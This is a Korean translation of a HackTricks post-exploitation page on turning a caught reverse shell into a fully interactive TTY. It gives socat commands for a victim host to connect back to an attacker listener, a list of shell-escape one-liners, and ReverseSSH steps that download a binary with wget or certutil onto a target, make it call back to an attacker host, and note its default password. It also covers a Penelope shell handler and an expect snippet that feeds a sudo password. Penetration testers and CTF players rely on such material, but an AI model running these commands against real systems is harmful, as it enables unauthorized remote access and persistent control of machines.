# <span class="translation-source-anchor" id="full-ttys"></span>완전한 TTY

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="full-tty"></span>완전한 TTY

`/etc/shells`에는 유효한 로그인 셸 경로명이 나열되어 있으며 일부 프로그램이 이를 참조합니다. PTY를 할당하기 위한 보편적인 필수 조건은 아닙니다.<sup>[[3]](#references)[[4]](#references)</sup> `pkexec` 같은 프로그램이 `SHELL`을 거부하면서 `The value for the SHELL variable was not found in the /etc/shells file`라고 표시하면, 정확한 셸 경로(예: `/bin/bash`)가 `/etc/shells`에 있는지 확인하세요.<sup>[[10]](#references)</sup> 아래의 `CTRL+Z`/`fg` 복구 절차는 Bash 작업 제어를 사용합니다. 현재 셸이 Bash가 아니라면 이 절차를 사용하기 전에 Bash를 시작하세요.<sup>[[7]](#references)</sup>

#### <span class="translation-source-anchor" id="python"></span>파이썬

Python의 `pty.spawn`은 현재 프로세스의 표준 입력, 출력 및 오류 스트림에 연결된 프로그램을 시작하므로, 이 세션에서 Bash가 의사 터미널을 사용할 수 있습니다.<sup>[[4]](#references)</sup>

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

> [!TIP]
> 다음 명령을 실행하여 **행**과 **열**의 **개수**를 확인할 수 있습니다. **`stty -a`**. `-a`는 현재 터미널 설정을 모두 출력합니다. 명령 출력은 터미널마다 다르므로 현재 세션에서 보고된 값을 사용하세요.<sup>[[11]](#references)</sup>

#### <span class="translation-source-anchor" id="script"></span>스크립트

`script` 유틸리티는 터미널 세션을 기록합니다. 여기서 `/dev/null`은 기록 파일을 버리고, `-q`는 시작 및 완료 메시지를 숨기며, `-c`는 기본 셸 대신 Bash를 실행합니다.<sup>[[5]](#references)</sup>

```bash
script /dev/null -qc /bin/bash #/dev/null is to not store anything
```

두 PTY 생성 방식 중 하나를 사용한 다음, Netcat 세션을 일시 중지하고 로컬 터미널을 원시 모드로 복원한 뒤 원격 터미널 환경과 크기를 설정합니다:

```bash
(inside the nc session) CTRL+Z;stty raw -echo; fg; ls; export SHELL=/bin/bash; export TERM=screen; stty rows 38 columns 116; reset;
```

#### socat

리스너는 현재 터미널을 로컬 에코가 비활성화된 원시 모드로 사용하고 포트 4444에서 TCP 연결을 수락합니다. 대상 명령은 pty를 할당하고, stderr를 결합하고, 세션을 생성하고, SIGINT를 전달한 뒤, 적절한 터미널 설정을 적용합니다. 자식 프로세스에 제어 터미널이 필요하다면 `ctty`를 추가하세요.<sup>[[6]](#references)</sup>

```bash
#Listener:
socat file:`tty`,raw,echo=0 tcp-listen:4444

#Victim:
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:10.0.3.4:4444
```

### <span class="translation-source-anchor" id="spawn-shells"></span>**셸 생성**

- `python -c 'import pty; pty.spawn("/bin/sh")'`
- `echo os.system('/bin/bash')`
- `/bin/sh -i`
- `script -qc /bin/bash /dev/null`
- `perl -e 'exec "/bin/sh";'`
- perl: `exec "/bin/sh";`
- ruby: `exec "/bin/sh"`
- lua: `os.execute('/bin/sh')`
- IRB: `exec "/bin/sh"`
- vi: `:!bash`
- vi: `:set shell=/bin/bash:shell`
- nmap(`--interactive`를 지원하는 구버전): `!sh`

Nmap의 이스케이프 방법은 버전에 따라 다릅니다. 이후 버전에서는 Nmap이 `--interactive` 모드를 제거했으므로 `!sh`는 구버전에서만 사용할 수 있습니다.<sup>[[13]](#references)</sup>

## ReverseSSH

**대화형 셸에 액세스**하고 **파일을 전송**하거나 **포트를 포워딩**하는 편리한 방법은 정적으로 링크된 SSH 서버 [ReverseSSH](https://github.com/Fahrj/reverse-ssh)를 대상에 올리는 것입니다.<sup>[[1]](#references)</sup>

아래는 프로젝트에서 공개한 UPX 압축 바이너리를 사용하는 `x86` 예시입니다. 다른 아키텍처나 릴리스 아티팩트는 [릴리스 페이지](https://github.com/Fahrj/reverse-ssh/releases/latest/)를 참고하세요.<sup>[[1]](#references)</sup>

1. 들어오는 SSH 연결을 받을 수 있도록 로컬 호스트를 준비합니다. 리스너 모드에서 `-l`은 리스너를 활성화하고, `-p 4444`는 대상의 연결을 수락할 포트를 지정합니다.<sup>[[1]](#references)</sup>

```bash
# Drop it via your preferred way, e.g.
wget -q https://github.com/Fahrj/reverse-ssh/releases/latest/download/upx_reverse-sshx86 -O /dev/shm/reverse-ssh && chmod +x /dev/shm/reverse-ssh

/dev/shm/reverse-ssh -v -l -p 4444
```

- (2a) Linux 대상. 동일한 `upx_reverse-sshx86` 아티팩트를 `/dev/shm/reverse-ssh`로 전송하고 실행 가능하게 만듭니다. 대상의 `-p 4444`는 위에서 지정한 리스너 포트를 선택하고, `kali@10.0.0.2`는 접속에 사용할 계정과 호스트를 지정합니다.<sup>[[1]](#references)</sup>

```bash
/dev/shm/reverse-ssh -p 4444 kali@10.0.0.2
```

- (2b) Windows 대상. 완전한 대화형 PowerShell을 사용하려면 Windows 10 빌드 17763이 필요합니다. [프로젝트 README](https://github.com/Fahrj/reverse-ssh#features)를 참조하세요.<sup>[[1]](#references)</sup>

```bash
# Drop it via your preferred way, e.g.
certutil.exe -f -urlcache https://github.com/Fahrj/reverse-ssh/releases/latest/download/upx_reverse-sshx86.exe reverse-ssh.exe

reverse-ssh.exe -p 4444 kali@10.0.0.2
```

Windows 예시에서는 `certutil`과 `-f -urlcache`를 사용합니다. Microsoft 문서에 따르면 `-f`는 URL 가져오기를 강제하며, 사용 가능한 매개변수는 버전마다 다를 수 있으므로 이 형식을 사용할 수 없다면 `certutil -?`를 확인하세요.<sup>[[12]](#references)</sup>

- 역방향 연결이 성공하면 ReverseSSH의 역방향 모드 리스너는 기본적으로 포트 `8888`에 바인딩됩니다(또는 `-b`로 지정한 값을 사용합니다). 들어오는 연결은 기본 비밀번호 `letmeinbrudipls`를 사용해 모든 사용자 이름을 허용합니다. 원격 셸은 `reverse-ssh(.exe)`를 실행한 계정의 권한으로 실행됩니다.<sup>[[1]](#references)</sup>

```bash
# Interactive shell access
ssh -p 8888 127.0.0.1

# Bidirectional file transfer
sftp -P 8888 127.0.0.1
```

## Penelope

[Penelope](https://github.com/brightio/penelope)는 Unix 계열의 역방향 셸을 자동으로 PTY로 업그레이드하고, Unix 계열 터미널의 크기를 조정하며, 셸 상호작용을 기록합니다. Windows 셸에서는 readline을 제공하지만 터미널 크기를 실시간으로 조정하지는 않습니다.<sup>[[2]](#references)</sup>

![Penelope 역방향 셸 핸들러 인터페이스](https://github.com/user-attachments/assets/27ab4b3a-780c-4c07-a855-fd80a194c01e)

`penelope`를 실행하면 기본적으로 `0.0.0.0:4444`에서 리스닝합니다. 이후 들어오는 Unix 계열 셸은 자동으로 업그레이드되고 기록될 수 있습니다.<sup>[[2]](#references)</sup>

![들어오는 셸을 처리하고 업그레이드하는 Penelope](https://github.com/user-attachments/assets/27ab4b3a-780c-4c07-a855-fd80a194c01e)

## <span class="translation-source-anchor" id="no-tty"></span>TTY 없음

어떤 이유로든 완전한 TTY를 얻을 수 없더라도 사용자 입력을 요구하는 프로그램과 **계속 상호작용할 수 있습니다** . 다음 예시에서 Expect는 `sudo`를 실행하고 비밀번호 프롬프트를 기다린 다음 비밀번호를 보내고 `interact`로 제어권을 반환합니다. `sudo -S`는 표준 입력에서 비밀번호를 읽습니다. 승인된 실습 환경에서만 사용하고 실제 자격 증명을 셸 기록이나 소스 파일에 넣지 마세요.<sup>[[8]](#references)[[9]](#references)</sup>

```bash
expect -c 'spawn sudo -S cat "/root/root.txt";expect "*password*";send "<THE_PASSWORD_OF_THE_USER>";send "\r\n";interact'
```

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [ReverseSSH - CTF 등을 위한 역방향 셸 기능을 갖춘 정적 링크 SSH 서버](https://github.com/Fahrj/reverse-ssh)
- [2] [Penelope - 작업을 자동화해 사용을 편리하게 하는 셸 핸들러](https://github.com/brightio/penelope)
- [3] [shells(5) — Linux 매뉴얼 페이지](https://man7.org/linux/man-pages/man5/shells.5.html)
- [4] [Python `pty` — Python 문서](https://docs.python.org/3/library/pty.html)
- [5] [script(1) — Linux 매뉴얼 페이지](https://man7.org/linux/man-pages/man1/script.1.html)
- [6] [socat(1) — Linux 매뉴얼 페이지](https://man7.org/linux/man-pages/man1/socat.1.html)
- [7] [Bash 참조 매뉴얼 — 작업 제어](https://www.gnu.org/s/bash/manual/bash.html)
- [8] [sudo(8) — Linux 매뉴얼 페이지](https://man7.org/linux/man-pages/man8/sudo.8.html)
- [9] [expect(1) — Linux 매뉴얼 페이지](https://man7.org/linux/man-pages/man1/expect.1.html)
- [10] [pkexec.c](https://github.com/polkit-org/polkit/blob/main/src/programs/pkexec.c)
- [11] [stty(1) — Linux 매뉴얼 페이지](https://man7.org/linux/man-pages/man1/stty.1.html)
- [12] [certutil](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/certutil)
- [13] [Nmap 변경 로그](https://nmap.org/changelog.html)

{{#include ../../banners/hacktricks-training.md}}
